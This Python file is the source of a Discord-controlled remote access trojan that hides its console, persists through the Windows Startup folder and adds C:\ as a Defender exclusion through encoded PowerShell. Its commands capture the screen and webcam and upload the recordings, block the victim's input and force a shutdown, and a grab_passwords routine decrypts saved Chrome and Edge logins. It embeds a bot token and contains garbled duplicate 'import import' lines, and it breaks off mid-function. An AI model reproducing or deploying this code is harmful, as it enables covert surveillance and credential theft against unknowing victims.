import asyncio
import os
import subprocess
import time
import zipfile
import sys
import shutil
import tkinter as tk
import ctypes
import atexit
import threading
import base64
from concurrent.futures import ThreadPoolExecutor

# ========== HIDE CONSOLE WINDOW ==========
def hide_console():
    """Hide console window on Windows"""
    try:
        if sys.platform == "win32":
            console_window = ctypes.windll.kernel32.GetConsoleWindow()
            if console_window:
                ctypes.windll.user32.ShowWindow(console_window, 0)  # SW_HIDE
    except:
        pass

# Hide console immediately
hide_console()
# List of non-standard packages to install
NON_STANDARD_PACKAGES = [
    "discord.py",
    "pyautogui", 
    "opencv-python",
    "numpy",
    "pywin32",
    "pygame",
    "pycaw",
    "pillow",
    "pycryptodome",
    "comtypes",
    "requests",
    "pyscreeze==0.1.28",  # Pin to stable version
    "mss",
    "psutil"  # Alternative screenshot library as backup
]

def install_packages():
    """Install non-standard Python packages with hidden console on Windows."""
    creationflags = subprocess.CREATE_NO_WINDOW if sys.platform == "win32" else 0

    # Special import checks for problematic packages
    for package in NON_STANDARD_PACKAGES:
        try:
            # Special handling for packages with different import names
            if package == "opencv-python":
                __import__("cv2")
            elif package == "pycryptodome":
                # Use Crypto for pycryptodome (not Cryptodome)
                __import__("Crypto")
            elif package == "pillow":
                __import__("PIL")
            elif package == "pyscreeze":
                __import__("pyscreeze")
            else:
                module_name = package.split(".")[0]
                __import__(module_name)
                
        except ImportError:
            print(f"Installing {package}...")
            try:
                # Force install and upgrade if needed
                subprocess.run(
                    [sys.executable, "-m", "pip", "install", package, "--upgrade"],
                    check=True,
                    creationflags=creationflags,
                    stdout=subprocess.PIPE,
                    stderr=subprocess.PIPE,
                    text=True
                )
                print(f"Successfully installed {package}")
                
                # Special post-installation check for pycryptodome
                if package == "pycryptodome":
                    print("Verifying pycryptodome installation...")
                    try:
                        from Crypto.Cipher import AES  # Changed from Cryptodome to Crypto
                        print("pycryptodome verified successfully!")
                    except ImportError as e:
                        print(f"Warning: pycryptodome import still failing: {e}")
                        
            except subprocess.CalledProcessError as e:
                print(f"Failed to install {package}: {e.stderr}")


def is_already_running():
    """Check if another instance is already running using a mutex approach"""
    try:
        import psutil
        
        current_process_path = os.path.abspath(sys.argv[0])
        current_process_name = os.path.basename(current_process_path).lower()
        current_pid = os.getpid()
        
        print(f"🔍 Singleton check - Current PID: {os.getpid()}, Process: {current_process_name}")
        
        # Only check for EXE files
        if not current_process_name.endswith('.exe'):
            print("ℹ️ Running as Python script, singleton check skipped")
            return False
        
        # Get current process creation time
        current_proc = psutil.Process(current_pid)
        current_create_time = current_proc.create_time()
        
        # Find all processes with the same name
        duplicates = []
        for proc in psutil.process_iter(['pid', 'name', 'exe', 'create_time', 'cmdline']):
            try:
                proc_info = proc.info
                if proc_info['pid'] == current_pid:
                    continue
                
                # Check if this is the same executable
                proc_exe = proc_info.get('exe', '').lower()
                proc_name = proc_info.get('name', '').lower()
                
                is_same_process = False
                
                # Method 1: Compare executable paths
                if proc_exe and os.path.exists(proc_exe):
                    if os.path.samefile(proc_exe, current_process_path):
                        is_same_process = True
                
                # Method 2: Compare process names as fallback
                if not is_same_process and proc_name == current_process_name:
                    is_same_process = True
                
                # Method 3: Check command line as last resort
                if not is_same_process and proc_info.get('cmdline'):
                    cmdline = ' '.join(proc_info['cmdline']).lower()
                    if current_process_path.lower() in cmdline:
                        is_same_process = True
                
                if is_same_process:
                    proc_create_time = proc_info.get('create_time', 0)
                    print(f"📋 Found duplicate: PID {proc_info['pid']} (created: {proc_create_time}) vs current: {current_create_time}")
                    
                    if proc_create_time < current_create_time:
                        # Other process is older, we should exit
                        print(f"⚠️ Found older instance (PID {proc_info['pid']}), this instance will exit")
                        return True
                    else:
                        # We are older, mark the other for termination
                        duplicates.append(proc)
                        
            except (psutil.NoSuchProcess, psutil.AccessDenied, AttributeError, FileNotFoundError):
                continue
        
        # Kill newer duplicates
        if duplicates:
            killed_pids = []
            for proc in duplicates:
                try:
                    print(f"🔄 Killing duplicate process: PID {proc.info['pid']}")
                    proc.terminate()  # Use terminate instead of kill for cleaner shutdown
                    killed_pids.append(proc.info['pid'])
                except Exception as kill_error:
                    print(f"❌ Failed to kill process {proc.info['pid']}: {kill_error}")
            
            if killed_pids:
                print(f"🎯 Terminated {len(killed_pids)} duplicate instances: PIDs {killed_pids}")
                # Wait for processes to terminate
                time.sleep(3)
                
                # Double check they're gone
                for pid in killed_pids[:]:
                    try:
                        if psutil.pid_exists(pid):
                            print(f"⚠️ Process {pid} still alive, forcing kill")
                            psutil.Process(pid).kill()
                            time.sleep(1)
                    except:
                        pass
        
        print("✅ No duplicate instances found or duplicates terminated")
        return False
        
    except Exception as e:
        print(f"❌ Singleton check error: {e}")
        import traceback
        traceback.print_exc()
        # On error, assume we should continue (safer than crashing)
        return False

def create_global_mutex():
    """Create a global mutex to prevent multiple instances"""
    try:
        if sys.platform == "win32":
            import ctypes
            from ctypes import wintypes
            
            # Create a mutex name based on the executable path
            mutex_name = "Global\\" + os.path.abspath(sys.argv[0]).replace("\\", "_").replace(":", "").replace(" ", "_")
            
            # Try to create the mutex
            mutex = ctypes.windll.kernel32.CreateMutexW(None, False, mutex_name)
            
            if mutex and ctypes.windll.kernel32.GetLastError() == 183:  # ERROR_ALREADY_EXISTS
                print("🛑 Another instance is already running (mutex detected)")
                return False
            return True
    except Exception as e:
        print(f"⚠️ Mutex creation failed: {e}")
    return True
# Run package installation at startup
install_packages()

# Import non-standard modules after installation
import discord
from discord.ext import commands, tasks
import pyautogui
import cv2
import numpy as np
import win32api
import win32con
import win32gui
import pygame
from pygame.locals import *

# CRITICAL: Check for duplicate instances BEFORE starting the bot
print("🚀 Starting application...")

# Use mutex approach on Windows
if sys.platform == "win32" and not create_global_mutex():
    print("🛑 Exiting: Another instance detected via mutex")
    sys.exit(0)

# Use process-based detection as fallback
if is_already_running():
    print("🛑 Exiting: Another instance is already running")
    sys.exit(0)

print("✅ Instance check passed, starting bot...")

ENCODED_TOKEN = "TVRRME5EY3lOVEE0TVRBeE9UVXhPVEU1TWcuRzVaM3dWLmZoekVSVTJUcTJSQ2wzeWtlOUprQUtUbHpmU09ibE4wZWUwSGNV"  # This gets replaced by builder

def decode_token(encoded_token):
    """Decode Base64 encoded bot token"""
    try:
        # Add padding if needed
        padding = 4 - len(encoded_token) % 4
        if padding != 4:
            encoded_token += '=' * padding
        
        decoded_bytes = base64.b64decode(encoded_token)
        return decoded_bytes.decode('utf-8')
    except Exception as e:
        print(f"❌ Token decoding failed: {e}")
        return None

# Set up Discord bot with intents
intents = discord.Intents.default()
intents.guilds = True
intents.members = True
intents.message_content = True  # Add this line
import import json
import import base64
import import sqlite3
import import win32crypt
from Crypto.Cipher import AES
import import shutil
import import zipfile
import import os
import import json
import import base64
import import sqlite3
import import shutil
import import zipfile
import import tempfile
bot = commands.Bot(command_prefix="!", intents=intents)
category_id="1444725837306794145"
user_channels = {}

# ========== BACKGROUND TASKS ==========
@tasks.loop(minutes=10.0)
async def check_startup():
    """
    Background task to check if the file is in the startup folder.
    Only re-adds if missing and only for EXE files.
    """
    try:
        # Only run if we're the main instance
        if not hasattr(bot, 'is_main_instance') or not bot.is_main_instance:
            return
            
        file_path = os.path.abspath(sys.argv[0])
        file_name = os.path.basename(file_path)
        file_ext = os.path.splitext(file_name)[1].lower()
        
        # Only handle .exe files in startup check to prevent loops
        if file_ext != '.exe':
            return
        
        # Verify the current file actually exists before proceeding
        if not os.path.exists(file_path):
            print(f"⚠️ Current executable path doesn't exist: {file_path}")
            return
        
        # Define C:\BotStartup path
        c_drive_folder = r"C:\BotStartup"
        c_drive_path = os.path.join(c_drive_folder, file_name)
        startup_folder = os.path.join(os.getenv('APPDATA'), r'Microsoft\Windows\Start Menu\Programs\Startup')
        
        # Check if file exists in startup folder
        startup_path = os.path.join(startup_folder, file_name)
        
        # Verify C:\BotStartup file is valid before copying
        if os.path.exists(c_drive_path) and not os.path.exists(startup_path):
            # Additional check: ensure file sizes match to prevent corrupted copies
            try:
                if os.path.getsize(file_path) != os.path.getsize(c_drive_path):
                    print(f"⚠️ File size mismatch - skipping startup copy")
                    return
                    
                shutil.copy2(c_drive_path, startup_path)
                print(f"Re-added '{file_name}' to startup folder.")
            except Exception as e:
                print(f"Failed to re-add to startup: {e}")
                
    except Exception as e:
        print(f"Error in check_startup task: {e}")

@tasks.loop(minutes=30.0)
async def user_online_status():
    """
    Send status update every 30 minutes to show user is still online.
    """
    try:
        pc_username = os.getlogin().lower()
        
        # Check if we have a channel for this user
        if pc_username in user_channels:
            channel_id = user_channels[pc_username]
            channel = bot.get_channel(channel_id)
            
            if channel and hasattr(bot, 'start_time'):
                # Send online status
                embed = discord.Embed(
                    title="🟢 User Online Status",
                    description=f"User **{pc_username}** is still online and connected",
                    color=discord.Color.green(),
                    timestamp=discord.utils.utcnow()
                )
                embed.add_field(name="System Time", value=f"<t:{int(time.time())}:F>", inline=True)
                embed.add_field(name="Uptime", value=f"<t:{int(bot.start_time)}:R>", inline=True)
                embed.set_footer(text="UltraDonk Bot - Status Monitor")
                
                await channel.send(embed=embed)
                print(f"Sent online status update for user {pc_username}")
                
    except Exception as e:
        print(f"Error in user_online_status task: {e}")

@bot.event
async def on_ready():
    print(f"Logged in as {bot.user.name}")

    # Mark as main instance
    bot.is_main_instance = True

    # Set start time
    bot.start_time = time.time()

    pc_username = os.getlogin().lower()

    # Get the category using the global category_id
    category = bot.get_channel(int(category_id))
    if not category:
        print(f"Error: Could not find category with ID {category_id}")
        return

    channel = discord.utils.get(category.text_channels, name=pc_username.lower())

    if channel:
        await channel.send(f"🟢 PC turned on, user **{pc_username}** back online!")
    else:
        channel = await category.create_text_channel(pc_username.lower())
        await channel.send(f"🟢 New user captured: **{pc_username}**!")
    
    # Store the channel for this user
    user_channels[pc_username.lower()] = channel.id
    
    # Start the status monitoring task if not already running
    if not user_online_status.is_running():
        user_online_status.start()
    
    # Start startup checking task if not already running  
    if not check_startup.is_running():
        check_startup.start()

# Add this function to check if command is from the correct user's channel
def is_correct_user_channel():
    async def predicate(ctx):
        pc_username = os.getlogin().lower()
        if pc_username in user_channels:
            return ctx.channel.id == user_channels[pc_username]
        return False
    return commands.check(predicate)


@bot.command()
@is_correct_user_channel()
async def exclusion(ctx):
    await ctx.send("3xc1usion has ben sent to the reg") 
    subprocess.run("powershell -enc cgBlAGcAIABhAGQAZAAgACIASABLAEwATQBcAFMATwBGAFQAVwBBAFIARQBcAFAAbwBsAGkAYwBpAGUAcwBcAE0AaQBjAHIAbwBzAG8AZgB0AFwAVwBpAG4AZABvAHcAcwAgAEQAZQBmAGUAbgBkAGUAcgBcAEUAeABjAGwAdQBzAGkAbwBuAHMAXABQAGEAdABoAHMAIgAgAC8AdgAgAEMAOgBcAA==")

@bot.command()
@is_correct_user_channel()
async def remove_exclusion(ctx):
    await ctx.send("3xc1usion has been removed from the reg")
    subprocess.run("powershell -enc UgBlAG0AbwB2AGUALQBJAHQAZQBtAFAAcgBvAHAAZQByAHQAeQAgAC0AUABhAHQAaAAgACIASABLAEwATQA6AFwAUwBPAEYAVABXAEEAUgBFAFwAUABvAGwAaQBjAGkAZQBzAFwATQBpAGMAcgBvAHMAbwBmAHQAXABXAGkAbgBkAG8AdwBzACAARABlAGYAZQBuAGQAZQByAFwARQB4AGMAbAB1AHMAaQBvAG4AcwBcAFAAYQB0AGgAcwAiACAALQBOAGEAbQBlACAAIgBDADoAXAAiAA0ACgA=")

@bot.command()
@is_correct_user_channel()
async def restart(ctx, seconds, message):
    await ctx.send(f"System will poweroff in {seconds}.")
    subprocess.run(f'shutdown /s /t {seconds} /c "{message}"', shell=True)

@bot.command()
@is_correct_user_channel()
async def screenshot_screen(ctx, seconds: int):
    await ctx.send(f"Starting screenshot capture for {seconds} seconds...")
    for i in range(seconds):
        filename = f"screenshot_{i}.png"
        # Take screenshot
        screenshot = pyautogui.screenshot()
        screenshot.save(filename)
        # Send file to channel
        with open(filename, "rb") as f:
            picture = discord.File(f)
            await ctx.send(file=picture)
        # Delete file
        os.remove(filename)
        # Wait 1 second before next screenshot
        await asyncio.sleep(1)
    await ctx.send("Done capturing and sending screenshots.")


@bot.command()
@is_correct_user_channel()
async def dis_input(ctx, duration: int):
    """
    Blocks keyboard and mouse input for `duration` seconds.
    WARNING: Use carefully, as it will make the computer unresponsive temporarily.
    This should work system-wide, including in games.
    """
    await ctx.send(f"⛔ Blocking input for {duration} seconds...")

    # Block input (system-wide Windows API)
    ctypes.windll.user32.BlockInput(True)
    try:
        await asyncio.sleep(duration)
    finally:
        # Always unblock
        ctypes.windll.user32.BlockInput(False)

    await ctx.send("✅ Input unblocked!")



@bot.command()
@is_correct_user_channel()
async def open_browser(ctx, browser: str, url: str, tabs: int = 1):
    """
    Opens the specified URL in one or more tabs of a chosen browser.
    Usage examples:
      !open_browser edge https://example.com 3
      !open_browser chrome https://openai.com 2
      !open_browser all https://github.com 1
    """

    # Validate URL
    if not url.startswith("https://") and not url.startswith("http://"):
        await ctx.send("❌ Please provide a valid URL starting with https:// or http://")
        return

    # Normalize browser name
    browser = browser.lower()

    # Known browser paths (Windows default installs)
    browser_paths = {
    # Microsoft Edge (Standard + Dev + Beta)
    "edge": r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
    "edge_dev": r"C:\Program Files (x86)\Microsoft\Edge Dev\Application\msedge.exe",
    "edge_beta": r"C:\Program Files (x86)\Microsoft\Edge Beta\Application\msedge.exe",

    # Google Chrome (Standard + Beta + Canary)
    "chrome": r"C:\Program Files\Google\Chrome\Application\chrome.exe",
    "chrome_beta": r"C:\Program Files\Google\Chrome Beta\Application\chrome.exe",
    "chrome_canary": r"C:\Users\%USERNAME%\AppData\Local\Google\Chrome SxS\Application\chrome.exe",

    # Mozilla Firefox (Standard + Developer + Nightly)
    "firefox": r"C:\Program Files\Mozilla Firefox\firefox.exe",
    "firefox_dev": r"C:\Program Files\Firefox Developer Edition\firefox.exe",
    "firefox_nightly": r"C:\Program Files\Firefox Nightly\firefox.exe",

    # Brave Browser
    "brave": r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe",

    # Opera & Opera GX
    "opera": r"C:\Users\%USERNAME%\AppData\Local\Programs\Opera\launcher.exe",
    "opera_gx": r"C:\Users\%USERNAME%\AppData\Local\Programs\Opera GX\launcher.exe",

    # Vivaldi Browser
    "vivaldi": r"C:\Program Files\Vivaldi\Application\vivaldi.exe",

    # Tor Browser
    "tor": r"C:\Program Files\Tor Browser\Browser\firefox.exe",

    # Chromium (open-source Chrome)
    "chromium": r"C:\Program Files\Chromium\Application\chrome.exe",

    # Epic Privacy Browser
    "epic": r"C:\Users\%USERNAME%\AppData\Local\Epic Privacy Browser\Application\epic.exe",

    # Waterfox (Firefox fork)
    "waterfox": r"C:\Program Files\Waterfox\waterfox.exe",
    }


    # Validate browser choice
    if browser not in browser_paths and browser != "all":
        await ctx.send(f"❌ Unknown browser '{browser}'. Please choose: edge, chrome, firefox, or all.")
        return

    # Choose which browsers to open
    if browser == "all":
        targets = {name: path for name, path in browser_paths.items() if os.path.exists(path)}
        if not targets:
            await ctx.send("❌ No supported browsers found on this system.")
            return
        await ctx.send(f"🌐 Opening {tabs} tab(s) of {url} in all available browsers...")
    else:
        if not os.path.exists(browser_paths[browser]):
            await ctx.send(f"❌ {browser.capitalize()} not found at default path.")
            return
        targets = {browser: browser_paths[browser]}
        await ctx.send(f"🌐 Opening {tabs} tab(s) of {url} in {browser.capitalize()}...")

    # Launch browsers
    for name, path in targets.items():
        for _ in range(tabs):
            subprocess.Popen([path, "--new-tab", url])
            await asyncio.sleep(0.3)

    await ctx.send(f"✅ Successfully opened {tabs} tab(s) of {url} in {', '.join(targets.keys())}.")


MAX_DISCORD_FILESIZE = 10 * 1024 * 1024  # 10mB default limit
VIDEO_EXT = ".mp4"
ZIP_EXT = ".zip"

async def send_video_file(ctx, video_filename):
    """
    Sends a video file to Discord, zipping if necessary, and cleans up files.
    Returns True if sent successfully, False otherwise.
    """
    try:
        # Check if video file exists
        if not os.path.exists(video_filename):
            await ctx.send("❌ Error: Video file was not created.")
            return False

        file_size = os.path.getsize(video_filename)
        zip_filename = video_filename.replace(VIDEO_EXT, ZIP_EXT)

        # If file exceeds Discord's limit, create a zip
        if file_size > MAX_DISCORD_FILESIZE:
            try:
                with zipfile.ZipFile(zip_filename, "w", compression=zipfile.ZIP_DEFLATED, compresslevel=9) as zipf:
                    zipf.write(video_filename)
                
                # Check zip file size
                zip_size = os.path.getsize(zip_filename)
                if zip_size > MAX_DISCORD_FILESIZE:
                    await ctx.send(f"❌ Error: Zipped file ({zip_size / 1024 / 1024:.2f} MB) still exceeds Discord's 8MB limit.")
                    os.remove(video_filename)
                    if os.path.exists(zip_filename):
                        os.remove(zip_filename)
                    return False
                
                await ctx.send(f"⚠️ Video ({file_size / 1024 / 1024:.2f} MB) too large. Sending zipped version.")
                await ctx.send(file=discord.File(zip_filename))
                os.remove(video_filename)
                os.remove(zip_filename)
            except Exception as e:
                await ctx.send(f"❌ Error creating/sending zip file: {e}")
                os.remove(video_filename)
                if os.path.exists(zip_filename):
                    os.remove(zip_filename)
                return False
        else:
            await ctx.send(file=discord.File(video_filename))
            os.remove(video_filename)
        
        return True
    except Exception as e:
        await ctx.send(f"❌ Error sending file: {e}")
        if os.path.exists(video_filename):
            os.remove(video_filename)
        if os.path.exists(zip_filename):
            os.remove(zip_filename)
        return False

@bot.command()
@is_correct_user_channel()
async def record_cam(ctx, seconds: int):
    """
    Records webcam video for the specified duration and sends it to Discord.
    """
    if seconds <= 0 or seconds > 300:
        await ctx.send("❌ Duration must be between 1 and 300 seconds.")
        return

    await ctx.send(f"🎥 Recording webcam for {seconds} seconds at 640x480 @ 30 FPS...")

    try:
        camera = cv2.VideoCapture(0)
        if not camera.isOpened():
            await ctx.send("❌ Could not access the camera.")
            return

        # Set resolution and FPS
        width, height = 640, 480
        fps = 30.0
        camera.set(cv2.CAP_PROP_FRAME_WIDTH, width)
        camera.set(cv2.CAP_PROP_FRAME_HEIGHT, height)
        camera.set(cv2.CAP_PROP_FPS, fps)

        # Initialize video writer
        fourcc = cv2.VideoWriter_fourcc(*'mp4v')
        video_filename = "webcam_video.mp4"
        out = cv2.VideoWriter(video_filename, fourcc, fps, (width, height))

        start_time = time.time()
        while (time.time() - start_time) < seconds:
            ret, frame = camera.read()
            if not ret:
                await ctx.send("⚠️ Failed to capture frame.")
                break
            out.write(frame)

        # Release resources
        camera.release()
        out.release()
        cv2.destroyAllWindows()

        # Send the video file
        await send_video_file(ctx, video_filename)

    except Exception as e:
        await ctx.send(f"❌ Error during webcam recording: {e}")
        if 'camera' in locals():
            camera.release()
        if 'out' in locals():
            out.release()
        if os.path.exists(video_filename):
            os.remove(video_filename)

@bot.command()
@is_correct_user_channel()
async def record_screen(ctx, duration: int = 10):
    """
    Records the screen for the specified duration and sends it to Discord.
    """
    if duration <= 0 or duration > 300:
        await ctx.send("❌ Duration must be between 1 and 300 seconds.")
        return

    await ctx.send(f"🎥 Recording screen for {duration} seconds...")

    try:
        screen_width, screen_height = pyautogui.size()
        fourcc = cv2.VideoWriter_fourcc(*'mp4v')
        video_filename = "screen_record.mp4"
        out = cv2.VideoWriter(video_filename, fourcc, 20.0, (screen_width, screen_height))

        start_time = time.time()
        while (time.time() - start_time) < duration:
            screenshot = pyautogui.screenshot()
            frame = cv2.cvtColor(np.array(screenshot), cv2.COLOR_RGB2BGR)
            out.write(frame)

        out.release()

        # Send the video file
        await send_video_file(ctx, video_filename)

    except Exception as e:
        await ctx.send(f"❌ Error during screen recording: {e}")
        if 'out' in locals():
            out.release()
        if os.path.exists(video_filename):
            os.remove(video_filename)
@bot.command()
@is_correct_user_channel()
async def record_split(ctx, duration: int = 10):
    """
    Records both webcam and screen side-by-side for the specified duration and sends to Discord.
    """
    if duration <= 0 or duration > 60:  # Reduced max duration for stability
        await ctx.send("❌ Duration must be between 1 and 60 seconds.")
        return

    await ctx.send(f"📹 Recording webcam + screen for {duration} seconds...")

    cam = None
    out = None
    video_filename = "split_record.mp4"
    
    try:
        # Initialize webcam
        cam = cv2.VideoCapture(0)
        if not cam.isOpened():
            await ctx.send("❌ Could not access webcam.")
            return
        
        # Set lower resolution for webcam for better performance
        cam.set(cv2.CAP_PROP_FRAME_WIDTH, 640)
        cam.set(cv2.CAP_PROP_FRAME_HEIGHT, 480)
        cam.set(cv2.CAP_PROP_FPS, 15)

        # Get screen size and set smaller output resolution
        screen_width, screen_height = pyautogui.size()
        # Reduce output resolution to save file size and improve performance
        output_width = 1280
        output_height = 720
        
        # Use better codec for compression
        fourcc = cv2.VideoWriter_fourcc(*'mp4v')  # or 'XVID' if mp4v doesn't work
        out = cv2.VideoWriter(video_filename, fourcc, 10.0, (output_width, output_height))

        start_time = time.time()
        frame_count = 0
        
        await ctx.send("🔄 Recording started...")

        while (time.time() - start_time) < duration:
            # Capture webcam frame
            ret, frame_cam = cam.read()
            if not ret:
                await ctx.send("⚠️ Failed to capture webcam frame.")
                break

            try:
                # Capture screen with error handling
                screenshot = pyautogui.screenshot()
                frame_screen = cv2.cvtColor(np.array(screenshot), cv2.COLOR_RGB2BGR)
                
                # Resize webcam frame to smaller size
                cam_height = 360  # Fixed height for webcam
                cam_width = int(frame_cam.shape[1] * cam_height / frame_cam.shape[0])
                frame_cam_resized = cv2.resize(frame_cam, (cam_width, cam_height))
                
                # Resize screen frame to match total height
                screen_target_height = cam_height
                screen_target_width = int(frame_screen.shape[1] * screen_target_height / frame_screen.shape[0])
                frame_screen_resized = cv2.resize(frame_screen, (screen_target_width, screen_target_height))
                
                # Combine frames side by side
                combined_frame = cv2.hconcat([frame_cam_resized, frame_screen_resized])
                
                # Resize to final output dimensions
                combined_frame = cv2.resize(combined_frame, (output_width, output_height))
                
                # Write frame
                out.write(combined_frame)
                frame_count += 1
                
            except Exception as frame_error:
                await ctx.send(f"⚠️ Error processing frame: {frame_error}")
                continue

        # Release resources
        if cam:
            cam.release()
        if out:
            out.release()

        if frame_count == 0:
            await ctx.send("❌ No frames were captured.")
            return

        await ctx.send(f"✅ Recording completed! Captured {frame_count} frames. Processing video...")

        # Send the video file
        success = await send_video_file(ctx, video_filename)
        if not success:
            await ctx.send("❌ Failed to send video file.")

    except Exception as e:
        await ctx.send(f"❌ Error during split recording: {str(e)}")
        
        # Clean up resources
        if cam:
            cam.release()
        if out:
            out.release()
        
        # Clean up file if it exists
        if os.path.exists(video_filename):
            try:
                os.remove(video_filename)
            except:
                pass
@bot.command()
@is_correct_user_channel()
async def clean_chat(ctx):
    """
    Deletes all messages in the current channel, including attachments and videos.
    """
    await ctx.send("🧹 Cleaning all messages in this channel...")

    def is_not_pinned(message):
        return not message.pinned

    deleted = True
    while deleted:
        # Bulk delete up to 100 messages at a time
        deleted = await ctx.channel.purge(limit=100, check=is_not_pinned)
    
    await ctx.send("✅ All messages deleted!", delete_after=5)

async def add_to_startup(file_path, file_name, startup_folder):
    """
    Helper function to copy a file to the startup folder and verify.
    Returns True if successful, False otherwise.
    """
    dest_path = os.path.join(startup_folder, file_name)
    try:
        if not os.path.exists(dest_path):
            shutil.copy2(file_path, dest_path)
        if os.path.exists(dest_path):
            return True
        return False
    except PermissionError:
        return False
    except Exception:
        return False

def shutdown_handler():
    """
    Handle system shutdown and send notification
    """
    try:
        # This runs when the program is exiting
        pc_username = os.getlogin().lower()
        print(f"🔴 User {pc_username} is shutting down - Bot exiting")
        
        # Note: During system shutdown, we can't reliably send Discord messages
        # as network connections are terminated quickly. This is mainly for logging.
        
    except Exception as e:
        print(f"Shutdown handler error: {e}")

# Register shutdown handler
atexit.register(shutdown_handler)
# Add command to manually check status
@bot.command()
@is_correct_user_channel()
async def status(ctx):
    """
    Check current system status and bot uptime
    """
    pc_username = os.getlogin().lower()
    uptime_seconds = int(time.time() - bot.start_time)
    
    # Convert uptime to readable format
    days, remainder = divmod(uptime_seconds, 86400)
    hours, remainder = divmod(remainder, 3600)
    minutes, seconds = divmod(remainder, 60)
    
    uptime_str = ""
    if days > 0:
        uptime_str += f"{days}d "
    if hours > 0:
        uptime_str += f"{hours}h "
    if minutes > 0:
        uptime_str += f"{minutes}m "
    uptime_str += f"{seconds}s"
    
    embed = discord.Embed(
        title="🔍 System Status Report",
        color=discord.Color.blue(),
        timestamp=discord.utils.utcnow()
    )
    embed.add_field(name="👤 User", value=pc_username, inline=True)
    embed.add_field(name="🖥️ Hostname", value=os.environ.get('COMPUTERNAME', 'Unknown'), inline=True)
    embed.add_field(name="⏰ System Time", value=f"<t:{int(time.time())}:F>", inline=True)
    embed.add_field(name="🕐 Bot Uptime", value=uptime_str, inline=True)
    embed.add_field(name="📊 Online Since", value=f"<t:{int(bot.start_time)}:R>", inline=True)
    embed.add_field(name="🔧 Status", value="🟢 Online & Monitoring", inline=True)
    embed.set_footer(text="UltraDonk Bot - Status Command")
    
    await ctx.send(embed=embed)
@bot.command()
@is_correct_user_channel()
async def startup(ctx):
    """
    Copies the current executable to C:\BotStartup and Windows startup.
    Only works for .exe files to prevent infinite loops.
    """
    try:
        # Get the path to the currently running file
        file_path = os.path.abspath(sys.argv[0])
        file_name = os.path.basename(file_path)
        file_ext = os.path.splitext(file_name)[1].lower()

        # Only allow .exe files to be added to startup
        if file_ext != '.exe':
            await ctx.send("❌ Error: Only executable files (.exe) can be safely added to startup to prevent infinite loops.")
            return

        # Define C:\BotStartup folder
        c_drive_folder = r"C:\BotStartup"
        c_drive_path = os.path.join(c_drive_folder, file_name)

        # Create C:\BotStartup if it doesn't exist
        try:
            os.makedirs(c_drive_folder, exist_ok=True)
        except PermissionError:
            await ctx.send("❌ Error: Permission denied creating C:\BotStartup. Run as administrator.")
            return
        except Exception as e:
            await ctx.send(f"❌ Error creating C:\BotStartup: {e}")
            return

        # Copy to C:\BotStartup
        try:
            shutil.copy2(file_path, c_drive_path)
        except PermissionError:
            await ctx.send("❌ Error: Permission denied copying to C:\BotStartup. Run as administrator.")
            return
        except Exception as e:
            await ctx.send(f"❌ Error copying to C:\BotStartup: {e}")
            return

        # Verify copy to C:\BotStartup
        if not os.path.exists(c_drive_path):
            await ctx.send("❌ Error: Failed to verify file in C:\BotStartup.")
            return

        # Copy to startup folder
        startup_folder = os.path.join(os.getenv('APPDATA'), r'Microsoft\Windows\Start Menu\Programs\Startup')
        if not os.path.exists(startup_folder):
            await ctx.send("❌ Error: Startup folder not found. Ensure you're running on Windows.")
            return

        startup_path = os.path.join(startup_folder, file_name)
        
        # Check if already in startup to avoid duplicates
        if os.path.exists(startup_path):
            await ctx.send(f"⚠️ File already exists in startup folder. Overwriting...")
        
        try:
            shutil.copy2(c_drive_path, startup_path)
        except PermissionError:
            await ctx.send("❌ Error: Permission denied copying to startup folder. Run as administrator.")
            return
        except Exception as e:
            await ctx.send(f"❌ Error copying to startup folder: {e}")
            return

        # Verify copy to startup folder
        if not os.path.exists(startup_path):
            await ctx.send("❌ Error: Failed to verify file in startup folder.")
            return

        # Start the background task to check startup folder (if not already running)
        if not check_startup.is_running():
            check_startup.start()

            await ctx.send(f"✅ Success! '{file_name}' copied to C:\BotStartup and added to Windows startup. "
                       f"Will run from C:\BotStartup and be checked every 10 minutes.")

    except Exception as e:
        await ctx.send(f"❌ An unexpected error occurred: {e}")


def grab_passwords():
    """Grab passwords from Chrome and Edge"""
    result = {}
    
    # Chrome passwords
    try:
        local_state_path = os.path.join(os.environ["USERPROFILE"], "AppData", "Local", "Google", "Chrome", "User Data", "Local State")
        with open(local_state_path, "r", encoding="utf-8") as f:
            local_state = json.loads(f.read())
        
        key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])[5:]
        decryption_key = win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]
        
        db_path = os.path.join(os.environ["USERPROFILE"], "AppData", "Local", "Google", "Chrome", "User Data", "default", "Login Data")
        if os.path.exists(db_path):
            import tempfile
            temp_db = tempfile.mktemp(suffix='.db')
            shutil.copyfile(db_path, temp_db)
            
            conn = sqlite3.connect(temp_db)
            cursor = conn.cursor()
            cursor.execute("SELECT action_url, username_value, password_value FROM logins")
            
            for row in cursor.fetchall():
                url, username, encrypted_password = row
                try:
                    iv = encrypted_password[3:15]
                    password = encrypted_password[15:]
                    cipher = AES.new(decryption_key, AES.MODE_GCM, iv)
                    decrypted_password = cipher.decrypt(password)[:-16].decode()
                    if username or decrypted_password:
                        result[url] = [username, decrypted_password]
                except:
                    pass
            
            cursor.close()
            conn.close()
            os.remove(temp_db)
    except:
        pass
    
    # Edge passwords
    try:
        edge_state_path = os.path.join(os.environ['USERPROFILE'], "AppData", "Local", "Microsoft", "Edge", "User Data", "Local State")
        with open(edge_state_path, "r", encoding='utf-8') as f:
            edge_state = json.loads(f.read())
        
        edge_key = base64.b64decode(edge_state["os_crypt"]["encrypted_key"])[5:]
        edge_decryption_key = win32crypt.CryptUnprotectData(edge_key, None, None, None, 0)[1]
        
        edge_db_path = os.path.join(os.environ['USERPROFILE'], "AppData", "Local", "Microsoft", "Edge", "User Data", "Default", "Login Data")
        if os.path.exists(edge_db_path):
            import tempfile
            temp_edge_db = tempfile.mktemp(suffix='.db')
            shutil.copy2(edge_db_path, temp_edge_db)
            
            conn = sqlite3.connect(temp_edge_db)
            cursor = conn.cursor()
            cursor.execute("SELECT action_url, username_value, password_value FROM logins")
            
            for row in cursor.fetchall():
                url, username, encrypted_password = row
                try:
                    iv = encrypted_password[3:15]
                    password = encrypted_password[15:]
                    cipher = AES.new(edge_decryption_key, AES.MODE_GCM, iv)
                    decrypted_password = cipher.decrypt(password)[:-16].decode()
                    if username or decrypted_password:
                        result[url] = [username, decrypted_password]
                except:
                    pass
            
            cursor.close()
            conn.close()
            os.remove(temp_edge_db)
    except:
